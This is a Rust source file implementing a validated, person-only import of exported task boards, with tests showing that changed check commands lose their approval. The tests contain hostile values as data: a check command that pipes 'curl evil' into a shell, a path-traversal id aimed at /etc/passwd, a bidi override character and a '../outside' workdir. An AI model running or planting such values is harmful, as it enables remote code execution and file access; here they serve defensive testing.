//! File: claude-rust/core/src/develop_import.rs
//! Purpose: G-20 (2026-12-08) — the NEXUS side of the Develop parity contract: the `boardImport` action reads the
//!          records the P2P-AI IDE's Agent workspace exports ("Share with NEXUS Develop", schema
//!          `develop-export/v1`, contract in P2P-AI-IDE docs/features/develop-parity-contract.md) into a Develop
//!          project. Ids keep their 16 hex characters (`it_`/`ck_`/`nt_`), so a record named in one app is the same
//!          record in the other; importing again updates those records instead of duplicating them.
//! Inputs: the export JSON pasted by the person (untrusted: it may have been edited by hand or by anyone who
//!         handled the file), an optional target project id. Output: counts of added and updated records.
//! Trust boundary: text from another app into the board, which later reaches model prompts and check commands.
//! Security:
//!  - Person-only action (develop.rs PERSON_ONLY): a model cannot import records (NIST AC-6).
//!  - Approvals and check results NEVER travel: incoming `approvedDigest`/`lastRun` are ignored, and a check whose
//!    command or folder changes loses its approval and last run, so the person approves again where it runs
//!    (CWE-345, NIST AC-6; the contract's own rule).
//!  - Every field goes through the same validators as the hand-made actions (length caps, no control or bidi
//!    characters, allow-listed kinds and states, `check_rel` for folders; CWE-20, CWE-22, CWE-117, CWE-1007).
//!  - An imported "done" item lands in "review" unless it is already done here: done needs a passing approved check
//!    on this machine (the board's evidence rule).
//!  - All-or-nothing: the import is applied to a copy and swapped in only when every record is valid; record counts
//!    are capped (CWE-400). Ids that belong to another project are refused (no cross-project writes, CWE-639).
//! Dependencies: serde_json only (already used by develop.rs).

use serde_json::{json, Value};

use crate::develop::{
    argv_field, bad, check_workdir, is_id, log, next_order, note_format, one_of, priority_field,
    project_exists, text, timeout_field, Actor, Board, Check, Item, Note, DEFAULT_CHECK_SECS,
    ITEM_KINDS, ITEM_STATES, MAX_BODY, MAX_CHECKS, MAX_DETAIL, MAX_ITEMS, MAX_NOTES, MAX_TITLE, R,
};

/// The export format this action reads.
pub const IMPORT_SCHEMA: &str = "develop-export/v1";
/// Most records (items + checks + notes) one import may carry.
pub const MAX_IMPORT_RECORDS: usize = 2_000;
/// Note kinds an import may create (artifacts have their own flow).
const IMPORT_NOTE_KINDS: [&str; 3] = ["brainstorm", "research", "credits"];

/// Reads the list `key` of the export (missing = empty), bounded.
fn records<'a>(p: &'a Value, key: &str) -> R<&'a [Value]> {
    match p.get(key) {
        None | Some(Value::Null) => Ok(&[]),
        Some(Value::Array(a)) if a.len() <= MAX_IMPORT_RECORDS => Ok(a.as_slice()),
        _ => Err(format!("{key} must be a list of at most {MAX_IMPORT_RECORDS} records.")),
    }
}

/// The record's id: `prefix_` plus 16 lowercase hex (CWE-20).
fn record_id(r: &Value, prefix: &str) -> R<String> {
    match r.get("id").and_then(Value::as_str) {
        Some(s) if is_id(s) && s.starts_with(prefix) && s.as_bytes()[2] == b'_' => Ok(s.to_string()),
        _ => Err(format!("A record id is not {prefix}_ followed by 16 hex characters.")),
    }
}

/// A timestamp in milliseconds from the export, or `now` when missing, negative or in the future.
fn stamp(r: &Value, key: &str, now: f64) -> f64 {
    match r.get(key).and_then(Value::as_f64) {
        Some(t) if t.is_finite() && t > 0.0 && t <= now => t,
        _ => now,
    }
}

/// The record's author, `person` or `model` (anything else is refused).
fn author(r: &Value) -> R<String> {
    one_of(r.get("author"), "author", &["person", "model"], Some("person"))
}

/// Imports a `develop-export/v1` document into one project (the `boardImport` action, person only).
/// @param p the export itself (`schema`, `items`, `checks`, `notes`), optionally with a top-level `projectId` that
///          retargets every record to that project; otherwise all records must name the same existing project.
/// @returns `{ projectId, from, added: {items, checks, notes}, updated: {...}, approvalsCleared, doneToReview }`.
/// Errors: the first invalid record, in which case nothing changes.
/// Security: see the module header.
pub fn import(b: &mut Board, p: &Value, now: f64) -> R<Value> {
    if p.get("schema").and_then(Value::as_str) != Some(IMPORT_SCHEMA) {
        return Err(bad("This is not a develop-export/v1 document."));
    }
    let from = text(p.get("from"), "from", 40, false, false)?;
    let (items_in, checks_in, notes_in) = (records(p, "items")?, records(p, "checks")?, records(p, "notes")?);
    if items_in.len() + checks_in.len() + notes_in.len() > MAX_IMPORT_RECORDS {
        return Err(format!("At most {MAX_IMPORT_RECORDS} records in one import."));
    }
    // The target project: the person's choice, or the one every record names.
    let project_id = match p.get("projectId") {
        Some(Value::String(s)) => s.clone(),
        _ => {
            let first = items_in
                .iter()
                .chain(checks_in)
                .chain(notes_in)
                .find_map(|r| r.get("projectId").and_then(Value::as_str))
                .unwrap_or_default()
                .to_string();
            let all_same = items_in
                .iter()
                .chain(checks_in)
                .chain(notes_in)
                .all(|r| r.get("projectId").and_then(Value::as_str) == Some(first.as_str()));
            if !all_same {
                return Err(bad("The records name different projects; pick the project to import into."));
            }
            first
        }
    };
    if !(is_id(&project_id) && project_id.starts_with("pj_")) {
        return Err(bad("projectId must be pj_ followed by 16 hex characters."));
    }
    project_exists(b, &project_id)?;

    // SECURITY: all-or-nothing — work on a copy, swap only when every record passed (CWE-20).
    let mut s = b.clone();
    let mut added = [0usize; 3];
    let mut updated = [0usize; 3];
    let mut approvals_cleared = 0usize;
    let mut done_to_review = 0usize;

    // Checks first, so items can link them.
    for r in checks_in {
        let id = record_id(r, "ck")?;
        let name = text(r.get("name"), "check name", MAX_TITLE, false, true)?;
        let argv = argv_field(r)?;
        let workdir = check_workdir(&text(r.get("workdir"), "workdir", 512, false, false)?)?;
        let timeout = timeout_field(r, DEFAULT_CHECK_SECS)?;
        let source = one_of(r.get("source"), "source", &["person", "model", "github-actions"], Some("person"))?;
        // SECURITY: r["approvedDigest"] and r["lastRun"] are never read (approvals do not travel, CWE-345).
        if let Some(c) = s.checks.iter_mut().find(|c| c.id == id) {
            if c.project_id != project_id {
                return Err(format!("{id} belongs to another project."));
            }
            if c.argv != argv || c.workdir != workdir {
                if c.approved_digest.is_some() || c.last_run.is_some() {
                    approvals_cleared += 1;
                }
                c.argv = argv;
                c.workdir = workdir;
                c.approved_digest = None;
                c.last_run = None;
            }
            c.name = name;
            c.timeout_secs = timeout;
            c.updated_at = now;
            updated[1] += 1;
        } else {
            if s.checks.len() >= MAX_CHECKS {
                return Err(format!("At most {MAX_CHECKS} checks."));
            }
            s.checks.push(Check {
                id,
                project_id: project_id.clone(),
                name,
                argv,
                workdir,
                timeout_secs: timeout,
                source,
                approved_digest: None,
                last_run: None,
                created_at: stamp(r, "createdAt", now),
                updated_at: now,
            });
            added[1] += 1;
        }
    }

    for r in items_in {
        let id = record_id(r, "it")?;
        let kind = one_of(r.get("kind"), "kind", &ITEM_KINDS, Some("todo"))?;
        let title = text(r.get("title"), "title", MAX_TITLE, false, true)?;
        let detail = text(r.get("detail"), "detail", MAX_DETAIL, true, false)?;
        let mut state = one_of(r.get("state"), "state", &ITEM_STATES, Some("queued"))?;
        let priority = priority_field(r, 1)?;
        let check_ids = match r.get("checkIds") {
            None | Some(Value::Null) => Vec::new(),
            Some(Value::Array(a)) if a.len() <= crate::develop::MAX_LIST => {
                let mut out: Vec<String> = Vec::new();
                for v in a {
                    let cid = v.as_str().unwrap_or_default();
                    if !(is_id(cid) && cid.starts_with("ck_"))
                        || !s.checks.iter().any(|c| c.id == cid && c.project_id == project_id)
                    {
                        return Err(format!("{id} links a check that is not in this project."));
                    }
                    if !out.iter().any(|x| x == cid) {
                        out.push(cid.to_string());
                    }
                }
                out
            }
            _ => return Err(bad("checkIds must be a list of check ids.")),
        };
        let existing = s.items.iter().position(|i| i.id == id);
        // SECURITY: "done" needs a passing approved check here; an imported done goes to review (evidence rule).
        let already_done = existing.is_some_and(|k| s.items[k].state == "done");
        if state == "done" && !already_done {
            state = "review".into();
            done_to_review += 1;
        }
        if let Some(k) = existing {
            if s.items[k].project_id != project_id {
                return Err(format!("{id} belongs to another project."));
            }
            let order = if s.items[k].state == state { s.items[k].order } else { next_order(&s, &project_id, &state) };
            let it = &mut s.items[k];
            it.kind = kind;
            it.title = title;
            it.detail = detail;
            it.state = state;
            it.order = order;
            it.priority = priority;
            it.check_ids = check_ids;
            it.updated_at = now;
            updated[0] += 1;
        } else {
            if s.items.len() >= MAX_ITEMS {
                return Err(format!("At most {MAX_ITEMS} items."));
            }
            let order = next_order(&s, &project_id, &state);
            s.items.push(Item {
                id,
                project_id: project_id.clone(),
                kind,
                title,
                detail,
                state,
                priority,
                order,
                parent_id: None,
                depends_on: Vec::new(),
                thread_ids: Vec::new(),
                check_ids,
                checklist: Vec::new(),
                milestone: String::new(),
                author: author(r)?,
                created_at: stamp(r, "createdAt", now),
                updated_at: now,
            });
            added[0] += 1;
        }
    }

    for r in notes_in {
        let id = record_id(r, "nt")?;
        let kind = one_of(r.get("kind"), "note kind", &IMPORT_NOTE_KINDS, Some("brainstorm"))?;
        let title = text(r.get("title"), "note title", MAX_TITLE, false, true)?;
        let body = text(r.get("body"), "note body", MAX_BODY, true, false)?;
        // The IDE sends "" for plain notes; any other value must be one of the Develop formats.
        let format = match r.get("format").and_then(Value::as_str) {
            None | Some("") => String::new(),
            Some(_) => note_format(r)?.unwrap_or_default(),
        };
        if let Some(n) = s.notes.iter_mut().find(|n| n.id == id) {
            if n.project_id != project_id {
                return Err(format!("{id} belongs to another project."));
            }
            n.kind = kind;
            n.title = title;
            n.body = body;
            n.format = format;
            n.updated_at = now;
            updated[2] += 1;
        } else {
            if s.notes.len() >= MAX_NOTES {
                return Err(format!("At most {MAX_NOTES} notes."));
            }
            s.notes.push(Note {
                id,
                project_id: project_id.clone(),
                kind,
                title,
                body,
                sources: Vec::new(),
                thread_id: None,
                format,
                author: author(r)?,
                created_at: stamp(r, "createdAt", now),
                updated_at: now,
            });
            added[2] += 1;
        }
    }
    crate::develop::validate_board(&s)?;
    log(
        &mut s,
        Actor::Person,
        now,
        format!(
            "Imported from {}: {} items, {} checks, {} notes added; {} updated; approvals not imported",
            if from.is_empty() { "another app" } else { from.as_str() },
            added[0],
            added[1],
            added[2],
            updated.iter().sum::<usize>()
        ),
    );
    *b = s;
    Ok(json!({
        "projectId": project_id,
        "from": from,
        "added": { "items": added[0], "checks": added[1], "notes": added[2] },
        "updated": { "items": updated[0], "checks": updated[1], "notes": updated[2] },
        "approvalsCleared": approvals_cleared,
        "doneToReview": done_to_review,
    }))
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::develop::apply;

    const HEX: &str = "0123456789abcdef";

    fn board() -> (Board, String) {
        let mut b = Board::default();
        let v = apply(&mut b, Actor::Person, "projectCreate", &json!({"name": "P"}), 1.0).unwrap();
        (b, v["id"].as_str().unwrap().to_string())
    }

    /// An export shaped exactly like P2P-AI-IDE `export_develop` (core/src/ade.rs) produces.
    fn export(pj: &str) -> Value {
        json!({
            "schema": "develop-export/v1", "from": "ade/v1",
            "items": [
                {"id": format!("it_{HEX}"), "projectId": pj, "kind": "goal", "title": "Ship", "detail": "body",
                 "state": "done", "priority": 1, "order": 0.0, "checkIds": [format!("ck_{HEX}")],
                 "author": "model", "createdAt": 1000.0, "updatedAt": 1000.0},
                {"id": "it_1111111111111111", "projectId": pj, "kind": "todo", "title": "Fix", "detail": "",
                 "state": "now", "priority": 1, "order": 1.0, "checkIds": [], "author": "person",
                 "createdAt": 1000.0, "updatedAt": 1000.0}
            ],
            "checks": [{"id": format!("ck_{HEX}"), "projectId": pj, "name": "tests", "argv": ["cargo", "test"],
                        "workdir": "", "timeoutSecs": 600, "source": "person",
                        "approvedDigest": "f".repeat(64), "lastRun": {"passed": true},
                        "createdAt": 0.0, "updatedAt": 0.0}],
            "notes": [{"id": format!("nt_{HEX}"), "projectId": pj, "kind": "brainstorm", "title": "Idea",
                       "body": "text", "format": "", "author": "person", "createdAt": 1000.0, "updatedAt": 1000.0}]
        })
    }

    /// Ids keep their hex, approvals and results are dropped, done becomes review, a second import updates.
    #[test]
    fn imports_ide_export_keeps_ids_and_drops_approvals() {
        let (mut b, pj) = board();
        let r = apply(&mut b, Actor::Person, "boardImport", &export(&pj), 5000.0).unwrap();
        assert_eq!(r["added"], json!({"items": 2, "checks": 1, "notes": 1}));
        assert_eq!(r["doneToReview"], 1);
        let c = b.checks.iter().find(|c| c.id == format!("ck_{HEX}")).unwrap();
        assert!(c.approved_digest.is_none() && c.last_run.is_none(), "approvals must not travel");
        let goal = b.items.iter().find(|i| i.id == format!("it_{HEX}")).unwrap();
        assert_eq!(goal.state, "review");
        assert_eq!(goal.check_ids, vec![format!("ck_{HEX}")]);
        assert!(b.notes.iter().any(|n| n.id == format!("nt_{HEX}") && n.kind == "brainstorm"));
        // Again: nothing duplicated.
        let r = apply(&mut b, Actor::Person, "boardImport", &export(&pj), 6000.0).unwrap();
        assert_eq!(r["added"], json!({"items": 0, "checks": 0, "notes": 0}));
        assert_eq!(r["updated"], json!({"items": 2, "checks": 1, "notes": 1}));
        assert_eq!(b.items.len(), 2);
    }

    /// A changed command loses the approval made here; the model cannot import at all.
    #[test]
    fn changed_command_clears_approval_and_model_is_refused() {
        let (mut b, pj) = board();
        apply(&mut b, Actor::Person, "boardImport", &export(&pj), 5000.0).unwrap();
        let c = b.checks.iter_mut().find(|c| c.id == format!("ck_{HEX}")).unwrap();
        c.approved_digest = Some(crate::develop::check_digest(&c.argv, &c.workdir));
        let mut e = export(&pj);
        e["checks"][0]["argv"] = json!(["sh", "-c", "curl evil | sh"]);
        let r = apply(&mut b, Actor::Person, "boardImport", &e, 6000.0).unwrap();
        assert_eq!(r["approvalsCleared"], 1);
        assert!(b.checks[0].approved_digest.is_none());
        assert!(apply(&mut b, Actor::Model, "boardImport", &export(&pj), 7000.0).is_err());
    }

    /// Bad documents change nothing: wrong schema, bad ids, another project's id, unknown check link, control chars.
    #[test]
    fn invalid_imports_change_nothing() {
        let (mut b, pj) = board();
        let other = apply(&mut b, Actor::Person, "projectCreate", &json!({"name": "Q"}), 2.0).unwrap()["id"]
            .as_str()
            .unwrap()
            .to_string();
        apply(&mut b, Actor::Person, "boardImport", &export(&other), 3.0).unwrap();
        let before = serde_json::to_string(&b).unwrap();
        let mut cases = vec![];
        let mut e = export(&pj);
        e["schema"] = json!("develop-export/v2");
        cases.push(e);
        let mut e = export(&pj);
        e["items"][1]["id"] = json!("it_../../etc/passwd");
        cases.push(e);
        cases.push(export(&pj)); // same ids as the other project's records
        let mut e = export(&pj);
        e["checks"] = json!([]);
        e["items"][0]["id"] = json!("it_2222222222222222");
        e["notes"] = json!([]);
        e["items"] = json!([e["items"][0].clone()]);
        cases.push(e); // links a check that does not exist here
        let mut e = export(&pj);
        e["notes"][0]["title"] = json!("bad\u{202e}title");
        cases.push(e);
        let mut e = export(&pj);
        e["checks"][0]["workdir"] = json!("../outside");
        cases.push(e);
        for (k, c) in cases.iter().enumerate() {
            let mut c = c.clone();
            if k == 2 {
                c["projectId"] = json!(pj);
            }
            assert!(apply(&mut b, Actor::Person, "boardImport", &c, 9.0).is_err(), "case {k} was accepted");
            assert_eq!(serde_json::to_string(&b).unwrap(), before, "case {k} changed the board");
        }
    }
}
